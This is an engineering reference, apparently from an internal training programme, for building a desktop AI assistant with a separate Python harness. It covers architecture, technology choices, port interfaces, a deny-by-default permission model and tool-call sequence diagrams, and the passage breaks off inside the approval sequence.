# Track 8 — AI Harness Engineering & Desktop Application Development

> **Fast-Track map (added 2026-12-20; see `book/`):**
> - **Roles (see `book/Appendix-A-Role-Guide.md`):** all roles A in the book; SYS/AIE build depth later if an organisation builds a desktop assistant
> - **Must (book week 5, chapter 7, Aware level):** Section 2 Core Concepts (2.1 definitions, 2.2 embedded analogies, 2.3 four principles).
> - **Should:** Section 5.1 Canonical event schema and Section 5.6 Permission model; Section 6.1-6.2 and Section 6.8 (tool call, approval, cancel sequences); Section 8.3-8.4 (path jail, prompt-injection posture; week 6, chapter 8).
> - **Later (long-term depth):** building the desktop harness: Section 3-4 architecture and technology decisions, Section 7 data model, Section 9-12 runtime/errors/packaging/testing, Section 13 the 24 subjects, Section 14 the 12 build increments, Section 17 open questions.

## Ultimate Reference (v1.0 — 2026-12-06)

> Audience: engineers following the AI roles program · Project: AI Systems Engineering · Track 8 of 9
> Purpose: one self-contained reference for designing and building a desktop AI assistant for an organisation and its harness, so you can continue in any chat without losing the plan.

---

## 0. How to Use This Document

**Status legend (used throughout):**

| Mark | Meaning |
|---|---|
| ✅ | Verified against current sources on 2026-12-06 (source listed in Section 0.2) |
| 🟡 | Established engineering knowledge, **not re-verified today**. Check the official docs before relying on it |
| ⚠️ | My recommendation or assumption. Challenge it |

**Reading order:**

1. Section 1–Section 4 once, to understand scope, concepts and architecture.
2. Section 5–Section 12 as the design reference (contracts, sequences, data, security).
3. Section 13 (curriculum) and Section 14 (build increments) as the working plan, one at a time.
4. Section 15–Section 17 for cross-track links, progress tracking and open questions.

**Code in this document** is *educational skeleton code*. It shows structure and concepts, is heavily commented, and is **not production-ready**. Library APIs change. Before running any snippet, check the library's current docs (Section 0.2 links, Section 18).

### 0.1 Ground rules (from the main project)

- One subject at a time. Do not advance with unresolved misunderstandings.
- Teach fundamentals before frameworks. Say what a framework abstracts away and what it does not.
- No invented benchmarks or specs. Hardware or performance numbers must state assumptions.
- Example integrations such as Open WebUI, Hermes and a hosted cloud LLM are **initial integrations, not permanent dependencies**.
- A hosted cloud LLM is *hosted inference*. Its weights cannot be self-hosted. Local organisation-hosted models are open-weight models served by vLLM/Ollama/NIM (Track 9).

### 0.2 Verification ledger (what was checked today)

| # | Fact | Status | Source |
|---|---|---|---|
| 1 | Latest stable MCP spec revision is **2026-07-28**. Stateless core: the `initialize/initialized` exchange and the `Mcp-Session-Id` header are retired. Each request carries protocol version, client info and capabilities in `_meta`. HTTP requests carry `Mcp-Method` (and `Mcp-Name` for tools/call, resources/read, prompts/get) headers so gateways can route/authorize. Multi Round-Trip Requests (MRTR) replace server-initiated mid-call requests over the stateless core. Dynamic Client Registration is deprecated in favor of Client ID Metadata Documents (CIMD). | ✅ | blog.modelcontextprotocol.io/posts/2026-07-28 |
| 2 | Extensions framework: MCP Apps and Tasks ship as extensions. One third-party guide (Microsoft, as of 2026-11-26) lists MCP Apps as *stable* and Tasks as *beta*. Maturity of Tasks differs by source, so check the spec site. Next revisions are targeted for 2027-03-30 and 2027-09-28 (March/September cadence). | ✅ (status of Tasks ⚠️ varies by source) | microsoft.github.io/mcp-azure-security-guide/whats-new |
| 3 | Open WebUI: `POST /api/chat/completions` is OpenAI-compatible, supports streaming, and can run server-side tools via `tool_ids` (including configured MCP tool servers). `GET /api/models` lists models. `POST /api/v1/messages` is compatible with a vendor-native messages API. File and knowledge endpoints exist (`/api/v1/files/`, `/api/v1/knowledge/{id}/file/add`). API keys inherit the creating user's permissions. Swagger `/docs` and `/openapi.json` are only served when `ENV=dev` (the Docker image sets `prod`). The docs themselves say the API changes often. | ✅ | docs.openwebui.com/reference/api-endpoints |
| 4 | Open WebUI **chat-history/conversation CRUD endpoints** (for synchronization) | 🟡 **Not verified**. Inspect the OpenAPI schema of *your* instance (enable `ENV=dev` on a test deployment) before designing sync | — |
| 5 | Hermes Agent (Nous Research): open source (MIT), Python, runs as CLI, TUI, native **Electron** desktop app, web dashboard, messaging gateways, and an **ACP server for IDEs**. Supports profiles (`~/.hermes/profiles/<name>/` with isolated config, sessions, skills, memory), skills compatible with the agentskills.io open standard, MCP integration, `hermes proxy` (OpenAI-compatible local proxy for OAuth providers), `hermes dashboard`. Config in `~/.hermes/config.yaml`, secrets in `~/.hermes/.env`. Full docs map: `hermes-agent.nousresearch.com/docs/llms.txt` | ✅ — **assumes the "Hermes agent environment" in your platform, if any, is this project** (⚠️ confirm) | hermes-agent.nousresearch.com/docs |
| 6 | Hermes programmatic HTTP/RPC API for third-party apps | 🟡 **Not verified**. Candidates: ACP, CLI one-shot (`hermes chat -q`), `hermes proxy`. Read `llms.txt` before choosing | — |
| 7 | Tauri 2.x (2.11 shipped July 2026 per a secondary source). Electron 44 stable on 2026-08-25 per one secondary source, while another secondary source still lists "34.x". **Sources conflict**, so check electronjs.org/releases. Size/RAM/startup "benchmarks" in blogs are indicative only. We did not measure them | ✅ existence/versions (⚠️ conflicting) | tech-insider.org, dev.to comparisons |
| 8 | Tauri has a built-in *sidecar* pattern for bundling an external binary (e.g. a Python harness) | ✅ (secondary source) | dev.to/gethopp |
| 9 | Electron security baseline (`contextIsolation`, no `nodeIntegration`, `sandbox`, CSP, narrow IPC) | 🟡 | electronjs.org/docs/latest/tutorial/security |
| 10 | Cloud provider Python SDK streaming, tool-use message format | 🟡 | the provider's API docs |

**Rule:** anything marked 🟡 or ⚠️ becomes a *verification task* at the start of the lesson that uses it (Section 17).

---

## 1. Mission, Scope and Non-Goals

### 1.1 Mission
Build a **general-purpose AI desktop assistant** (not only a coding assistant) that:

- Runs on a user's PC (Windows first, others later).
- Offers chat, multiple conversations, and isolated workspaces/projects.
- Talks to hosted cloud LLMs first, local open-weight models later.
- Integrates agent runtimes (Hermes first, replaceable), tools, skills and MCP servers.
- Reads/creates/edits files and runs approved commands **only with explicit permission**.
- Connects to Open WebUI where technically supported, giving a consistent experience between browser and desktop.
- Is packaged, updatable, secure, testable, observable.

### 1.2 Non-goals for Track 8 (point to other tracks)

| Topic | Where it lives |
|---|---|
| How agents reason, plan, memory theory, multi-agent patterns | Track 3 |
| Configuring Hermes / Open WebUI as products | Track 4 |
| RAG pipelines, chunking, embeddings, rerankers | Track 5 |
| Fine-tuning, evals of models | Track 6 |
| Company-wide auth/SSO, Kubernetes, observability stack, cost governance | Track 7 |
| GPU servers, vLLM/Ollama, quantization, model serving | Track 9 |

Track 8 owns: **application engineering, harness engineering, integration architecture, local execution, permission/sandbox design, user experience, packaging.**

### 1.3 Place in the five-layer reference architecture

| Layer | Track 8 involvement |
|---|---|
| 1. Employee Interface | **Primary.** The desktop app is a Layer-1 client. Open WebUI is another Layer-1 client |
| 2. API Gateway & Identity | Desktop app is a *client* of the organisation gateway (later). Locally, the harness has its own small authenticated API |
| 3. AI Orchestration | **Primary.** The harness is a local orchestrator. Hermes and others are pluggable runtimes behind adapters |
| 4. Model Serving | Consumed through the provider abstraction (hosted now, local later) |
| 5. Enterprise Data | Consumed through tools/MCP/RAG connectors with permissions |

---

## 2. Core Concepts: What Is an AI Harness?

### 2.1 Definitions (precise, non-overlapping)

| Term | What it is | What it is **not** |
|---|---|---|
| **LLM** | A function: token sequence in → next-token distribution out. Stateless. Cannot touch your PC | Not an agent, not a product |
| **Model API / provider** | A network service that hosts an LLM behind an HTTP API with its own message/tool schema | Not your application logic |
| **Agent runtime** | Software that runs a loop: call model → parse tool calls → execute tools → feed results back → repeat. Examples: Hermes, commercial coding agents' loops, LangGraph graphs | Not a UI; not necessarily secure |
| **Orchestration engine** | Coordinates multiple steps/agents/workflows (branching, retries, state) | A harness may embed one, but they are different things |
| **AI harness** | The *runtime environment around the model* that gives an agent a safe, observable, controllable body: provider abstraction, tool registry, permission engine, sandbox, context builder, session persistence, event streaming, cancellation, logging | Not the model; not the UI |
| **Desktop application** | The user-facing shell: windows, rendering, OS integration, approvals UI, installer, updater | Should contain as little *agent logic* as possible |

**One-sentence version:** *The model is the brain, the agent loop is the behavior, the harness is the body and nervous system with safety interlocks, and the desktop app is the face.*

### 2.2 Embedded/automotive analogies (use these to reason)

| AUTOSAR / embedded concept | Harness equivalent | Why the analogy holds |
|---|---|---|
| RTE: mediates between SW-Cs and BSW; SW-Cs never touch hardware directly | **Harness mediates between model and system.** The model never touches files, shell or network directly. It *requests*, the harness *decides and executes* | Enforced indirection is the safety mechanism |
| MCAL / BSW abstraction layers | **Provider adapters, filesystem adapter, terminal adapter** | Swap the hardware (provider/OS) without touching application logic |
| UDS diagnostic sessions (0x10) and SecurityAccess (0x27) | **Permission modes and escalation** (read-only → ask → auto-approve within scope) | Capability is gated by session state and explicit unlock |
| UDS services/DIDs with defined request/response formats | **Tool registry with JSON schemas** | Typed, enumerable, versioned interface |
| OS-Applications, MPU memory protection, freedom from interference (ISO 26262) | **Sandboxing, path jails, process isolation** | A fault or compromise in one partition must not spread |
| DLT / DEM / DTC with freeze-frame | **Structured logs, audit trail, error reports with context snapshot** | Post-mortem debugging without reproduction |
| Watchdog | **Run timeouts, heartbeats, kill switch** | Bounded execution |
| SIL/HIL test benches, recorded bus traces | **Fake provider + recorded transcripts (golden runs)** | Deterministic regression tests for a non-deterministic component |
| ARXML / declarative configuration | **Declarative config (tool manifests, policies, profiles)** | Behavior changes without code changes |
| Requirements ↔ tests traceability | **Increment acceptance criteria ↔ automated tests** (Section 14) | You already think this way |

> The model's output is **untrusted input**, like a message received from the CAN bus: validate it, bound it, never execute it blindly.

### 2.3 The four architectural principles of this track

1. **One canonical event stream.** Everything (provider chunks, tool calls, permissions, errors) is normalized into one internal event schema (Section 5.1). UI, logs, persistence and replay all consume that same stream.
2. **Ports and adapters (hexagonal).** Core logic depends on *interfaces* (provider port, runtime port, tool port, store port). Hosted LLMs, Open WebUI, Hermes, SQLite, Windows are *adapters* behind those ports.
3. **Deny by default, approve explicitly, bind approvals to exact actions.** Policy is data, not scattered `if` statements.
4. **Local-first, replayable, observable.** Append-only logs and a local database are the source of truth. Anything can be replayed offline against a fake provider.

---

## 3. Reference Architecture

### 3.1 Component diagram

```mermaid
flowchart TB
  subgraph L1["Layer 1 - Employee Interface"]
    UI["Desktop UI - renderer<br/>React + TypeScript"]
    SHELL["Desktop shell - main process<br/>windows, tray, dialogs, updater"]
    OWUI_UI["Open WebUI in browser"]
  end

  subgraph HARNESS["Local Harness - sidecar process"]
    API["Local API<br/>REST + SSE on 127.0.0.1"]
    RUN["Run manager<br/>agent loop, cancel, background tasks"]
    CTX["Context builder<br/>history, compaction, instructions"]
    POL["Permission and policy engine"]
    TOOLS["Tool registry"]
    MCPC["MCP client manager"]
    SKILLS["Skills loader"]
    STORE["Store - SQLite<br/>conversations, runs, audit"]
    SECR["Secret provider<br/>OS credential store"]
  end

  subgraph PORTS["Adapters"]
    PROV["Provider adapters<br/>Hosted vendor-native, OpenAI-compatible, local"]
    RT["Agent runtime adapters<br/>native loop, Hermes, others"]
    FS["Filesystem adapter"]
    TERM["Terminal and sandbox adapter"]
    SYNC["Open WebUI sync adapter"]
  end

  subgraph L2["Layer 2 - Gateway and Identity - later"]
    GW["Company gateway<br/>SSO, RBAC, audit"]
  end

  subgraph L3["Layer 3 - External orchestration"]
    HERMES["Hermes agent"]
    MCPS["MCP servers"]
  end

  subgraph L4["Layer 4 - Model serving"]
    HOSTEDLLM["Hosted cloud LLM API"]
    LOCAL["Open-weight models<br/>vLLM, Ollama, NIM"]
  end

  subgraph L5["Layer 5 - Enterprise data"]
    DATA["RAG, Jira, Confluence, repos"]
  end

  UI <--> SHELL
  UI -->|"HTTP + SSE, bearer token"| API
  API --> RUN
  RUN --> CTX
  RUN --> POL
  RUN --> TOOLS
  RUN --> PROV
  RUN --> RT
  TOOLS --> MCPC
  TOOLS --> FS
  TOOLS --> TERM
  TOOLS --> SKILLS
  RUN --> STORE
  PROV --> SECR
  PROV --> HOSTEDLLM
  PROV --> LOCAL
  PROV -.->|"later via gateway"| GW
  RT --> HERMES
  MCPC --> MCPS
  MCPS --> DATA
  SYNC <--> OWUI_UI
  SYNC --> STORE
```

### 3.2 Process model (what actually runs on the PC)

```mermaid
flowchart LR
  subgraph OS["Windows user session"]
    M["Shell main process<br/>trusted, minimal logic"]
    R["Renderer process<br/>sandboxed web UI"]
    H["Harness process - Python<br/>127.0.0.1:random port"]
    M1["MCP server A - stdio child"]
    M2["MCP server B - stdio child"]
    C1["Command sandbox process"]
    HR["Hermes process<br/>optional"]
  end
  M -->|"spawns, owns lifecycle"| H
  M <-->|"IPC via preload bridge"| R
  R -->|"HTTP + SSE + token"| H
  H -->|"spawns"| M1
  H -->|"spawns"| M2
  H -->|"spawns, restricted"| C1
  H -->|"adapter"| HR
```

Design rules for this process model:

- The **shell** is small and boring: window management, OS dialogs, starting/stopping the harness, auto-update. No agent logic.
- The **harness is a separate process** with a localhost API. This is the single most important decision: it makes the UI replaceable (Electron ↔ Tauri ↔ web), lets the harness be tested without a UI, and lets a future company-hosted harness reuse the same API.
- The harness binds to `127.0.0.1` on a random port with a **per-launch bearer token** generated by the shell (Section 8.2). Never bind to `0.0.0.0`.
- **Children of the harness (MCP servers, commands) are the dangerous part.** Treat each as a potentially hostile partition (Section 8).

### 3.3 Responsibility allocation

| Responsibility | Desktop app (shell + UI) | Harness | External services |
|---|---|---|---|
| Rendering chat, markdown, code, diffs, streaming text | ✅ | | |
| Window/tray/notifications/file-picker/deep links | ✅ | | |
| **Showing** approval prompts | ✅ | | |
| **Deciding** whether an action needs approval (policy) | | ✅ | |
| Enforcing permissions, path jails, timeouts | | ✅ | |
| Agent loop, tool dispatch, cancellation | | ✅ | |
| Provider abstraction, retries, streaming normalization | | ✅ | |
| Context construction and compaction | | ✅ | |
| Local persistence (conversations, runs, audit) | | ✅ | |
| Secrets retrieval at call time | | ✅ (via OS store) | |
| MCP client lifecycle | | ✅ | |
| Model inference | | | Hosted LLM API / vLLM / Ollama / NIM |
| Company SSO, RBAC, central audit | | thin client | Gateway / IdP (Track 7) |
| Enterprise knowledge (RAG), Jira, Confluence | | via tools/MCP | Track 5 systems |
| Hermes agent loop (when delegated) | | adapter | Hermes process |
| Browser chat history of Open WebUI | | sync adapter | Open WebUI server |
| Installer, updates | shell | | Update server |

### 3.4 Replaceability matrix (the "do not assume permanence" requirement)

| If we remove… | What changes | What must NOT change |
|---|---|---|
| **Open WebUI** | Delete `OpenWebUISyncAdapter` and its provider entry. Import conversations once if desired | Local conversation store, UI, harness core |
| **Hermes** | Delete `HermesAdapter`. Use `NativeRuntime`. Skills stay if they use the open skill format | `AgentRuntime` port, event schema, permission engine |
| **Hosted cloud LLM API** | Point provider config at an OpenAI-compatible local endpoint (vLLM/Ollama) | Provider port; only prompt tuning/tool-format quirks change |
| **Electron** (→ Tauri or web) | Rewrite shell + preload only | The entire harness and most of the UI code |
| **Python harness** (→ another language) | Reimplement the local API contract (Section 5.4) | UI, contract tests (they define correctness) |
| **SQLite** | Reimplement the `Store` port | Schema semantics |

> Test of good architecture: *each row above must be a one-folder change.* If it is not, a boundary leaked.

---

## 4. Technology Decisions

### 4.1 Decision matrix: desktop shell

| Criterion | Electron | Tauri 2 | Native (WinUI/.NET, Qt) |
|---|---|---|---|
| Language(s) | TypeScript (main + renderer) | Rust core + web UI | C#/C++ |
| Ecosystem for AI chat UIs (markdown, code highlight, diff views) | Largest | Same web UI libs | Smaller |
| Bundle size / RAM | Larger (bundles Chromium) 🟡 | Smaller (system WebView) 🟡 | Smallest |
| Sidecar (external process) support | Manual `child_process` | Built-in sidecar concept ✅ | Manual |
| Rendering consistency across OSes | High (same Chromium) | Varies by OS WebView 🟡 | Native per OS |
| Team skill needed | JS/TS | JS/TS **plus Rust** | C#/C++ |
| Maturity for large desktop apps | Very high (VS Code, etc.) 🟡 | Growing | High |
| Precedent in our stack | **Hermes ships an Electron desktop app** ✅ | — | — |

**⚠️ Recommendation (default, challengeable):** **Electron + React + TypeScript for the shell/UI, Python for the harness as a separate sidecar process.**

Reasoning:

- You are not yet a JS/TS/Python developer (to be assessed). One extra language (Rust) on top is a large learning tax for an *optional* size benefit.
- Because the harness is a separate process behind an HTTP contract, **switching to Tauri later is a shell-only rewrite** (Section 3.4).
- Python has the richest agent/MCP/provider SDK ecosystem, and Hermes is Python, so adapters are natural.
- Tauri is the right call if installer size/RAM become hard requirements *and* a Rust-capable engineer exists. Revisit at Increment 12.

**Decision point:** the formal decision is made in Lesson 3 after your diagnostic (Section 13). The above is the starting hypothesis.

### 4.2 Decision matrix: harness language

| Option | Pros | Cons | Verdict |
|---|---|---|---|
| **Python (FastAPI)** | Best AI SDKs (cloud provider SDKs, OpenAI, official `mcp`), Hermes interop, fast iteration, aligns with Tracks 3–7 | Packaging a sidecar is more work; GIL (mostly irrelevant, work is I/O bound) | ⚠️ **Default** |
| TypeScript/Node | One language end-to-end with Electron; strong MCP SDK | Weaker for local-model/ML tooling; shares process-isolation habits with the UI | Valid alternative |
| Rust | Performance, memory safety, single binary | Highest learning cost; thinner AI SDK ecosystem | Later, for hot paths only |
| C++ | You know it | Wrong tool for this domain | No |

### 4.3 Recommended stack and libraries

**Shell / UI (TypeScript)**

| Purpose | Library | Notes |
|---|---|---|
| Shell | `electron` | 🟡 pin version; verify current stable |
| Build/package | `electron-builder`, `electron-updater` | 🟡 NSIS installer, auto-update |
| Bundler | `vite` (+ `electron-vite` or similar) | |
| UI | `react`, `typescript` | |
| State | `zustand` (or Redux Toolkit) | Event-sourced chat state (Section 9) |
| Server-state | `@tanstack/react-query` | Non-streaming REST |
| Styling | `tailwindcss`, `shadcn/ui` (Radix) | |
| Markdown | `react-markdown`, `remark-gfm`, `rehype-sanitize` | **Sanitize**: model output is untrusted |
| Code highlight | `shiki` | |
| Diff view | `diff`, `react-diff-viewer` or Monaco diff | For file-edit approvals |
| Validation | `zod` | Validate every event off the wire |
| Unit tests | `vitest`, `@testing-library/react` | |
| E2E | `playwright` (Electron support) | 🟡 |

**Harness (Python 3.11+)**

| Purpose | Library | Notes |
|---|---|---|
| HTTP API | `fastapi`, `uvicorn` | Async I/O |
| Schemas | `pydantic` v2 | Events, tools, config |
| SSE | `sse-starlette` (or hand-rolled `StreamingResponse`) | |
| HTTP client | `httpx` | Async, streaming |
| Hosted provider | your cloud provider's SDK | Hosted cloud LLM |
| OpenAI-compatible | `openai` | Works for Open WebUI, vLLM, Ollama, NIM (all expose OpenAI-style endpoints ⚠️ verify per server) |
| MCP | `mcp` (official Python SDK) | ⚠️ API is evolving with the 2026-07-28 spec. Verify |
| Persistence | `sqlite3`/`aiosqlite`, optionally `sqlalchemy` | Start with plain SQL |
| Secrets | `keyring` | Windows Credential Manager / macOS Keychain / Secret Service |
| Process mgmt | `psutil`, `pywin32` (Job Objects) | Kill process trees |
| Path filtering | `pathspec` | `.gitignore`-style rules |
| Logging | `structlog` or stdlib `logging` + JSON formatter | |
| Tracing (later) | `opentelemetry-*` | Track 7 |
| Tests | `pytest`, `pytest-asyncio`, `respx` (mock httpx) | |
| Freezing | `pyinstaller` (onedir) or `nuitka` | 🟡 for sidecar packaging |
| Lint/type | `ruff`, `mypy` or `pyright` | |
| Env | `uv` (or `venv` + pip) | |

**Dev environment:** Windows 11 + WSL2 optional, VS Code, Node LTS, Python 3.11+, Git, `pnpm` or `npm`.

---

## 5. Contracts (the Ports)

> These interfaces are the heart of the design. If you get them right, every integration is replaceable.

### 5.1 Canonical event schema

Everything that happens in a *run* is an event with a monotonic `seq`. The UI renders from events. The store persists events. Replay re-feeds events.

```python
# harness/events.py   (educational skeleton)
from __future__ import annotations
from typing import Annotated, Literal, Union, Any
from pydantic import BaseModel, Field
import time, uuid

def _id() -> str:
    return uuid.uuid4().hex

class Base(BaseModel):
    # Every event is addressable and ordered. seq is assigned by the RunManager,
    # not by the producer, so ordering is a harness guarantee (like a bus arbitration).
    seq: int = 0
    run_id: str = ""
    ts: float = Field(default_factory=time.time)

class RunStarted(Base):
    type: Literal["run.started"] = "run.started"
    conversation_id: str = ""
    provider: str = ""
    model: str = ""

class TextDelta(Base):
    type: Literal["text.delta"] = "text.delta"
    message_id: str = ""
    text: str = ""

class ToolCallRequested(Base):
    # The MODEL asked for this. Nothing has been executed. Treat args as untrusted input.
    type: Literal["tool.requested"] = "tool.requested"
    call_id: str = ""
    tool: str = ""
    args: dict[str, Any] = {}
    args_hash: str = ""          # sha256 of canonical JSON. Approvals bind to this.

class PermissionRequested(Base):
    type: Literal["permission.requested"] = "permission.requested"
    request_id: str = Field(default_factory=_id)
    call_id: str = ""
    summary: str = ""            # human-readable: "Write 3 files in C:/proj/src"
    risk: Literal["low", "medium", "high"] = "medium"
    preview: dict[str, Any] = {} # e.g. unified diff, command line, paths

class PermissionResolved(Base):
    type: Literal["permission.resolved"] = "permission.resolved"
    request_id: str = ""
    decision: Literal["allow_once", "allow_always_scoped", "deny"] = "deny"
    decided_by: Literal["user", "policy", "timeout"] = "user"

class ToolStarted(Base):
    type: Literal["tool.started"] = "tool.started"
    call_id: str = ""

class ToolOutputDelta(Base):
    type: Literal["tool.output"] = "tool.output"
    call_id: str = ""
    stream: Literal["stdout", "stderr", "info"] = "stdout"
    text: str = ""

class ToolCompleted(Base):
    type: Literal["tool.completed"] = "tool.completed"
    call_id: str = ""
    ok: bool = True
    result_summary: str = ""     # what the MODEL will see (bounded, sanitized)
    truncated: bool = False

class Usage(Base):
    type: Literal["usage"] = "usage"
    input_tokens: int = 0
    output_tokens: int = 0

class RunError(Base):
    type: Literal["run.error"] = "run.error"
    code: str = ""               # stable machine code, e.g. "provider.rate_limited"
    message: str = ""
    retryable: bool = False

class RunFinished(Base):
    type: Literal["run.finished"] = "run.finished"
    reason: Literal["completed", "cancelled", "error", "max_iterations"] = "completed"

Event = Annotated[
    Union[RunStarted, TextDelta, ToolCallRequested, PermissionRequested,
          PermissionResolved, ToolStarted, ToolOutputDelta, ToolCompleted,
          Usage, RunError, RunFinished],
    Field(discriminator="type"),
]
```

**Why this matters:** this one schema is the "CAN database (DBC)" of your system. Every component speaks it. The Open WebUI adapter, the Hermes adapter and your native loop all *translate their world into these events*.

### 5.2 Provider port (Layer 4 abstraction)

```python
# harness/providers/base.py
from typing import Protocol, AsyncIterator, Literal, Any
from pydantic import BaseModel

class ToolSpec(BaseModel):
    name: str
    description: str
    input_schema: dict          # JSON Schema. Both vendor-native and OpenAI-style APIs accept this shape (wrapped differently)

class Msg(BaseModel):
    role: Literal["system", "user", "assistant", "tool"]
    content: Any                 # str or structured blocks. Adapters translate

class ChatRequest(BaseModel):
    model: str
    messages: list[Msg]
    tools: list[ToolSpec] = []
    max_tokens: int = 4096
    temperature: float | None = None

# Provider-neutral stream items. Adapters MUST translate vendor chunks into these.
class PText(BaseModel):   text: str
class PToolCall(BaseModel): id: str; name: str; args: dict   # emitted once complete
class PUsage(BaseModel):  input_tokens: int; output_tokens: int
class PStop(BaseModel):   reason: Literal["end_turn", "tool_use", "max_tokens", "other"]

class Provider(Protocol):
    name: str
    async def stream(self, req: ChatRequest) -> AsyncIterator[PText | PToolCall | PUsage | PStop]: ...
    async def list_models(self) -> list[str]: ...
    # Capabilities let the harness degrade gracefully (e.g. local model without tool calling)
    capabilities: dict   # {"tools": bool, "vision": bool, "streaming_tool_args": bool, "max_context": int}
```

**Provider facts you must know:**

- *Hosted cloud LLM* = a vendor-native messages API (own schema: content blocks, `tool_use`/`tool_result`). 🟡
- *OpenAI-compatible* servers (Open WebUI `/api/chat/completions` ✅, vLLM, Ollama, NIM) use the Chat Completions schema (`tool_calls`, `role: "tool"`). Open WebUI also exposes a vendor-native-compatible `/api/v1/messages` ✅.
- Therefore **two adapter families** cover almost everything: `HostedProvider` and `OpenAICompatProvider`. Switching to local models (Track 9) = a new `base_url`, not a new architecture. ⚠️ Local models vary a lot in tool-calling quality. Capabilities flags and evals (Track 6) are needed.

### 5.3 Agent runtime port (Layer 3 abstraction)

```python
# harness/runtimes/base.py
from typing import Protocol, AsyncIterator

class RuntimeSession(Protocol):
    id: str
    async def send(self, user_message: str, attachments: list | None = None) -> AsyncIterator["Event"]: ...
    async def cancel(self) -> None: ...
    async def close(self) -> None: ...

class AgentRuntime(Protocol):
    name: str                                   # "native", "hermes-acp", "hermes-cli"
    async def list_profiles(self) -> list[dict]: ...   # runtime-specific "agent profiles"
    async def list_skills(self, profile: str | None) -> list[dict]: ...
    async def open_session(self, *, profile: str | None, workspace: str,
                           permission_bridge: "PermissionBridge") -> RuntimeSession: ...
```

**The permission bridge is the crux.** If an external runtime (Hermes) executes tools *itself*, our permission engine is bypassed unless:

1. the runtime *delegates approval requests to us* (protocol support required, ⚠️ verify ACP/Hermes), **or**
2. we run the runtime inside our sandbox with a restricted workspace and credentials (defense in depth), **or** both.

> Never assume "Hermes has its own approvals" equals "our policy is enforced." They are two separate policy engines unless integrated.

### 5.4 Local harness API (UI ↔ harness)

| Method & path | Purpose |
|---|---|
| `GET /v1/health` | Liveness, version, protocol version |
| `GET/POST /v1/workspaces` | List/create workspace (a root folder + settings) |
| `GET/POST /v1/conversations` | List/create conversations (scoped to a workspace) |
| `GET /v1/conversations/{id}/messages` | History |
| `POST /v1/conversations/{id}/runs` | Start a run (user message in). Returns `run_id` immediately |
| `GET /v1/runs/{run_id}/events` | **SSE stream** of events. Supports `Last-Event-ID` to resume after reconnect |
| `POST /v1/runs/{run_id}/cancel` | Cooperative cancel |
| `POST /v1/permissions/{request_id}` | Submit decision `{decision, scope?}` |
| `GET /v1/providers`, `PUT /v1/providers/{id}` | Provider config (no secrets in responses) |
| `PUT /v1/secrets/{name}` | Write-only secret setter (stored in OS credential store) |
| `GET /v1/tools`, `GET/PUT /v1/mcp/servers` | Tool and MCP management |
| `GET /v1/skills` | Skills catalog |
| `GET /v1/audit?run_id=` | Audit trail |

Why **start run + separate SSE** instead of one streaming POST: reconnection, multiple viewers, background runs, cancel and permission calls all need a stable `run_id` handle. This also generalizes to background and long-running tasks (Section 9.4).

Every request carries `Authorization: Bearer <launch-token>` and is validated with a constant-time compare. Requests with unexpected `Origin` headers are rejected (Section 8.2).

### 5.5 Tool port

```python
# harness/tools/base.py
from typing import Protocol, Any, AsyncIterator
from pydantic import BaseModel

class ToolMeta(BaseModel):
    name: str                          # stable id: "fs.read", "fs.write", "shell.run", "mcp.github.create_issue"
    description: str                   # this text is PROMPT: the model reads it. Write it carefully
    input_schema: dict
    side_effects: bool                 # False = read-only. Drives default policy
    risk: str                          # "low" | "medium" | "high"
    scopes: list[str] = []             # permission scopes this tool touches: ["fs:read", "net:none"]

class Tool(Protocol):
    meta: ToolMeta
    async def preview(self, args: dict, ctx: "ToolContext") -> dict: ...   # produce diff/command for the approval UI, NO side effects
    async def run(self, args: dict, ctx: "ToolContext") -> AsyncIterator["ToolChunk"]: ...
```

`preview()` is separate from `run()` on purpose: approval UIs must show *exactly what will happen* (a diff, a command line) before anything executes.

### 5.6 Permission model

**Dimensions** (a permission is a tuple):

| Dimension | Examples |
|---|---|
| **Subject** | which workspace/project/profile |
| **Capability** | `fs.read`, `fs.write`, `fs.delete`, `shell.exec`, `net.http`, `mcp.<server>.<tool>` |
| **Resource scope** | path globs (`C:/proj/**`), host allowlist, command allowlist |
| **Duration** | once / this run / this session / persistent |
| **Origin** | user, policy file, enterprise admin (admin rules override user) |

**Modes (like UDS sessions):**

| Mode | Behavior |
|---|---|
| `read_only` | Only tools with `side_effects=False`. No shell |
| `ask` (default) | Reads inside workspace auto-allowed. Writes, shell, network → prompt |
| `auto_scoped` | Pre-approved rules auto-allow, everything else prompts |
| `locked` | Nothing executes, chat only |

**Rule evaluation (deny-wins):**

```mermaid
flowchart TD
  A["Tool call requested"] --> B{"Enterprise policy denies?"}
  B -- yes --> X["DENY and audit"]
  B -- no --> C{"Workspace policy denies?"}
  C -- yes --> X
  C -- no --> D{"Resource inside allowed scope?<br/>path jail, host list"}
  D -- no --> X
  D -- yes --> E{"Matches an allow rule<br/>for this mode?"}
  E -- yes --> G["ALLOW and audit"]
  E -- no --> F["ASK user<br/>approval bound to call_id + args_hash"]
  F -- allow --> G
  F -- deny or timeout --> X
```

Approval **binding**: an approval is valid only for the exact `(call_id, args_hash)` shown to the user. This prevents time-of-check/time-of-use swaps where the model changes arguments after the user approves.

---

## 6. Sequence Diagrams

### 6.1 One chat turn with a tool call (core loop)

```mermaid
sequenceDiagram
  autonumber
  participant U as User
  participant UI as Desktop UI
  participant API as Harness API
  participant RM as Run Manager
  participant CB as Context Builder
  participant P as Provider Adapter
  participant LLM as Model API
  participant POL as Policy Engine
  participant T as Tool Registry

  U->>UI: types message, presses send
  UI->>API: POST /conversations/id/runs
  API->>RM: create run, persist user message
  API-->>UI: 202 run_id
  UI->>API: GET /runs/run_id/events (SSE)
  RM->>CB: build context (history, instructions, tools)
  CB-->>RM: ChatRequest
  RM->>P: stream(request)
  P->>LLM: HTTPS streaming request
  LLM-->>P: text chunks
  P-->>RM: PText
  RM-->>UI: SSE text.delta
  LLM-->>P: tool_use block
  P-->>RM: PToolCall
  RM-->>UI: SSE tool.requested
  RM->>POL: decide(call)
  POL-->>RM: ALLOW
  RM->>T: run(tool, args)
  T-->>RM: output chunks and result
  RM-->>UI: SSE tool.started, tool.output, tool.completed
  RM->>CB: append tool result to history
  RM->>P: stream(next request)
  P->>LLM: HTTPS streaming request
  LLM-->>P: final text
  P-->>RM: PText and PStop end_turn
  RM-->>UI: SSE text.delta, run.finished
  RM->>RM: persist events and final assistant message
```

### 6.2 Tool call that needs user approval

```mermaid
sequenceDiagram
  autonumber
  participant RM as Run Manager
  participant POL as Policy Engine
  participant T as Tool fs.write
  participant UI as Desktop UI
  participant U as User

  RM->>POL: decide(fs.write, args)
  POL-->>RM: ASK
  RM->>T: preview(args)
  T-->>RM: unified diff and path list
